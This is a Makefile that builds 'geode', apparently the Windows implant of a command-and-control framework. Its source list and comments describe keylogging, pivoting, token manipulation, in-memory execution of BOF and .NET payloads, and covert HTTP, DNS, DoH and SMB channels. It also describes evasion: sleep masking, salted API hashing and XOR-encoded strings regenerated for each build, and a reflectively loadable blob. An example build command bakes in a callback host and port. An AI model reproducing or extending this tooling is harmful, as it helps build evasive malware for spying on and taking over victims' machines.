# geode implant - Windows x64, cross-compiled from Linux with mingw-w64.
# (make's built-in CC=cc means we must assign, not ?=; command line still wins.)
#
# The server-side payload builder drives this with BUILD/OUT pointed at an
# isolated directory and bakes the payload config in through EXTRA_CPPFLAGS,
# e.g. (no agent identity - the implant registers on its first check-in):
#   make BUILD=<dir> OUT=<dir>/geode.exe \
#        EXTRA_CPPFLAGS='-DHALITE_HOST="10.0.0.5" -DHALITE_PORT=4444 -DHALITE_PAYLOAD_ID=42' \
#        HALITE_HASH_SALT=<fresh-random-hex>   (per-build hash/string salt)
CC           := x86_64-w64-mingw32-gcc
HOSTCC       ?= cc
# -fno-tree-loop-distribute-patterns: GCC 16.2 -O2 rewrites pic_memset's
# byte-fill loop into a call to memset(). With our own memset (this build is
# -nostdlib, no CRT) that is circular: memset's body inlines pic_memset, and
# the inlined loop becomes "jmp memset" - so every memset(n>0) spins forever
# (the beacon hangs in config init). The flag keeps the loops inline; the PIC
# build (-Os) never triggered it anyway.
CFLAGS       ?= -O2 -std=c11 -Wall -Wextra -Wno-unused-parameter \
                -fno-tree-loop-distribute-patterns
EXTRA_CPPFLAGS ?=
# HALITE_NO_CRT: no C runtime in either build — the tolower shims key off
# it (see pic_mem.c).
CPPFLAGS      = -Isrc -I$(GEN) -DHALITE_NO_CRT $(EXTRA_CPPFLAGS)
# -lgcc last: -nostdlib also drops the compiler runtime, and i386 needs
# libgcc's 64-bit division helpers (__udivmoddi4 & co) for pic_fmt.c.
LDLIBS        = -lkernel32 -lws2_32 -ladvapi32 -liphlpapi -lgdi32 -lgcc

BUILD ?= build
OUT   ?= $(BUILD)/geode.exe

SRC = src/main.c src/util.c src/wire.c src/pic_api.c src/pic_alloc.c src/pic_fmt.c \
      src/pic_mem.c src/sleep.c src/sleep_mask.c src/sleep_cipher.c src/sleep_rop.c \
      src/transport.c \
      src/profile.c src/wirecrypt.c \
      src/http.c src/tcp.c src/dns.c src/doh.c src/smb.c src/transport_smb.c \
      src/tasks.c src/keylog.c src/pivot.c src/bof.c src/dotnet.c src/token.c
OBJ = $(SRC:src/%.c=$(BUILD)/%.o)

# PIC blob: same sources, compiled -fPIC -DHALITE_PIC, linked -nostdlib with
# pic_main as the entry, then binified into a manual-map-ready .bin. Objects
# live in a subdirectory of BUILD so a build-dir wipe (the builder does one
# per payload) also clears them.
PIC_BUILD ?= $(BUILD)/pic
PIC_OUT   ?= $(BUILD)/geode.bin
PIC_OBJ    = $(SRC:src/%.c=$(PIC_BUILD)/%.o)
# PIC-only size knob: -Os trims the blob toward the <60 KB target without
# touching the exe build (CFLAGS keeps -O2 there). No -fdata-sections here:
# this mingw puts zero-initialized per-variable sections in .data$<var> WITH
# file contents (all zeros), so g_pic_modules & co would cost ~14 KB of dead
# blob; without it they land in .bss (rawsize 0, zeroed by the loader's
# VirtualAlloc/memset - see tools/blobtest.c). -ffunction-sections stays for
# --gc-sections code trimming; data is ~15 KB and wholly referenced anyway.
PIC_OPT ?= -Os
PIC_CFLAGS = $(CFLAGS) -DHALITE_PIC -fPIC -ffunction-sections $(PIC_OPT)

# Per-build hash/string salt. tools/mkhash derives the salted ROR13-64 seed
# and the XOR key from it and generates $(GEN)/pic_hash.h - the export/module
# hash table plus the XOR-encoded runtime strings shared by both builds.
# src/api_names.def is the single name list both the import table (pic_api.c)
# and mkhash include, so they cannot drift. The server passes a fresh random
# salt per payload (builder.cr); 0 keeps local/dev builds deterministic.
HALITE_HASH_SALT ?= 0
GEN             ?= $(BUILD)/gen
PIC_HASH_HDR     = $(GEN)/pic_hash.h

# Standalone hello-world blob (tools/pichello.c): a minimal PIC image that
# resolves printf at runtime and prints "hello world". Built .text-only -
# tools/pichello.ld discards every auxiliary section the PE linker would
# otherwise emit, so the binified blob has file data in .text alone.
PICHELLO_OBJ = $(PIC_BUILD)/pichello.o
PICHELLO_OUT ?= $(BUILD)/pichello.bin

.PHONY: all clean pic pichello blobtest bof_sample boftest

all: $(OUT)

pic: $(PIC_OUT)

# Minimal standalone PIC hello-world (tools/pichello.c); run on Windows:
# blobtest.exe pichello.bin
pichello: $(PICHELLO_OUT)

# Reflective-loader harness for the pic blob (developer tool; run on
# Windows: blobtest geode.bin [run_seconds]).
blobtest: $(BUILD)/blobtest.exe

# BOF authoring sample (tools/bof_sample.c) compiled the way an author
# compiles theirs (-c only, bof.h on the include path), and the standalone
# loader harness for it (run on Windows: boftest build\bof_sample.obj
# [arg...]).
bof_sample: $(BUILD)/bof_sample.obj

boftest: $(BUILD)/boftest.exe

# Exe: same linking model as the PIC blob — -nostdlib with exe_entry as
# the PE entry (no mingw CRT startup, so nothing allocates before
# api_init), kernel32/ws2_32/... through the import libraries above.
$(OUT): $(OBJ)
	$(CC) $(CFLAGS) -nostdlib -Wl,-e,exe_entry -o $@ $^ $(LDLIBS)

# Compiler-generated header dependencies (-MMD -MP): every object gets a
# .d sibling listing its real headers. The hand-maintained prerequisite
# lists this replaces had drifted (main.o was missing pic_fmt.h /
# pivot.h / profile.h, tasks.o pivot.h, the wire/transport objects
# pic_alloc.h, the sleep objects util.h, ...), so a header edit could
# leave stale objects linked into the binary. pic_hash.h stays an
# explicit prerequisite of both compile rules (a new salt regenerates
# it; the builder wipes the build dir per payload, so a fresh salt
# always does).
DEPFLAGS = -MMD -MP -MF $(@:.o=.d)

$(BUILD)/%.o: src/%.c $(PIC_HASH_HDR) | $(BUILD)
	$(CC) $(CPPFLAGS) $(CFLAGS) $(DEPFLAGS) -c -o $@ $<

$(PIC_BUILD)/%.o: src/%.c $(PIC_HASH_HDR) | $(PIC_BUILD)
	$(CC) $(CPPFLAGS) $(PIC_CFLAGS) $(DEPFLAGS) -c -o $@ $<

# Build-time hash/string constants: host build of mkhash over the shared
# name list, run with the build salt.
$(PIC_HASH_HDR): tools/mkhash.c src/api_names.def | $(GEN)
	$(HOSTCC) -O2 -std=c11 -Wall -Wextra -o $(GEN)/mkhash tools/mkhash.c
	$(GEN)/mkhash $(HALITE_HASH_SALT) > $@

$(PIC_BUILD)/binify: tools/binify.c | $(BUILD)
	$(HOSTCC) -O2 -std=c11 -Wall -Wextra -o $@ $<

$(BUILD)/blobtest.exe: tools/blobtest.c | $(BUILD)
	$(CC) -O2 -std=c11 -Wall -Wextra -o $@ $<

$(BUILD)/bof_sample.obj: tools/bof_sample.c src/bof.h | $(BUILD)
	$(CC) $(CPPFLAGS) $(CFLAGS) -c -o $@ $<

$(BUILD)/boftest.exe: tools/boftest.c src/bof.h | $(BUILD)
	$(CC) -O2 -std=c11 -Wall -Wextra -Isrc -o $@ $<

$(PIC_OUT): $(PIC_OBJ) $(PIC_BUILD)/binify tools/geode.ld
	x86_64-w64-mingw32-ld -shared -e pic_main -nostdlib --gc-sections \
	    --no-insert-timestamp --script tools/geode.ld \
	    -o $(PIC_BUILD)/geode.so $(PIC_OBJ)
	$(PIC_BUILD)/binify $(PIC_BUILD)/geode.so $@

$(PICHELLO_OBJ): tools/pichello.c | $(PIC_BUILD)
	$(CC) $(CFLAGS) -fPIC -ffunction-sections -fdata-sections -fno-ident \
	    -c -o $@ $<

$(PICHELLO_OUT): $(PICHELLO_OBJ) $(PIC_BUILD)/binify tools/pichello.ld | $(PIC_BUILD)
	x86_64-w64-mingw32-ld -shared -e pic_hello -nostdlib --gc-sections \
	    --no-insert-timestamp --exclude-all-symbols \
	    --script tools/pichello.ld -o $(PIC_BUILD)/pichello.so \
	    $(PICHELLO_OBJ)
	$(PIC_BUILD)/binify $(PIC_BUILD)/pichello.so $@

$(BUILD):
	mkdir -p $@

$(PIC_BUILD):
	mkdir -p $@

$(GEN):
	mkdir -p $@

clean:
	# build-x86 is the x86 variant's alternate BUILD directory; wipe it
	# even when BUILD points at its default (or somewhere else).
	rm -rf $(BUILD) $(PIC_BUILD) build-x86

# Pull in the compiler-generated dependency files (see DEPFLAGS above);
# they cover BOTH object trees and every header the sources include.
-include $(wildcard $(BUILD)/*.d) $(wildcard $(PIC_BUILD)/*.d)